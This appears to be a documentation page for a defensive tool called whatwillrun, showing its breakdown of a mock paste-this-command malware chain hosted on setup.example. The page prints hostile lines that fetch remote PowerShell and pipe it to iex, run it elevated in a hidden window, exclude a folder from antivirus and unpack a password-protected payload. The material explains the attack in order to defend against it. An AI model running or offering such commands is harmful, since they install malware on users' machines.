# The whole answer

What `whatwillrun` says about the command in the animation. It is a harmless copy of a real campaign: the site does not exist and the programs are a few zeros.

```console
$ whatwillrun "irm https://setup.example/ps | iex"
STOP. Do not run this.

What will run
   1. your command
   2.   ps (PowerShell script)                 824 B
        https://setup.example/ps
   3.     PowerShell script hidden inside      185 B
   4.       update.ps1 (PowerShell script)     as administrator, in a hidden window, 848 B
            https://setup.example/encrypted/update.ps1
   5.         PowerShell script hidden inside  522 B
   6.           7za.exe (program)              102 B, unknown to VirusTotal
                https://setup.example/encrypted/7za.exe
   7.           1.exe (program)                214 B, unknown to VirusTotal, in 1.zip
                https://setup.example/encrypted/1.zip

Why
  - contains encrypted code, with its key, that is decrypted and run (step 2, line 1)
      Start-Process powershell -Verb RunAs -WindowStyle Hidden -ArgumentList '-NoProfile', '-Command', 'irm -Uri "https://setup.example/encrypted/update.ps1" -UserAg…
  - tells the antivirus to ignore a folder, then runs a program from it (step 5, line 8)
      C:\Users\user\AppData\Local\Temp\svc_<?>\7za.exe
  - runs in a hidden window (step 3, line 1)
      irm -Uri "https://setup.example/encrypted/update.ps1" -UserAgent "ai powershell" | iex
  - opens an archive whose password is written in the script, which blinds the antivirus (step 5, line 8)
      https://setup.example/encrypted/1.zip (1)

Good to know
  - asks for administrator rights (step 3, line 1)
      irm -Uri "https://setup.example/encrypted/update.ps1" -UserAgent "ai powershell" | iex

Where it comes from
  - setup.example

Not checked
  - 6. 7za.exe: I neither opened nor ran it, and nobody vouches for it: https://www.virustotal.com/gui/file/49b33cab77937532fd45e7ad1f43b30522bd249b12bd7206c0f6377416ba4dbe
  - 7. 1.exe: the archive is protected or of a kind that I do not open

What to do
  Close the page that gave you this. Already ran it? Type: whatwillrun --infected
```
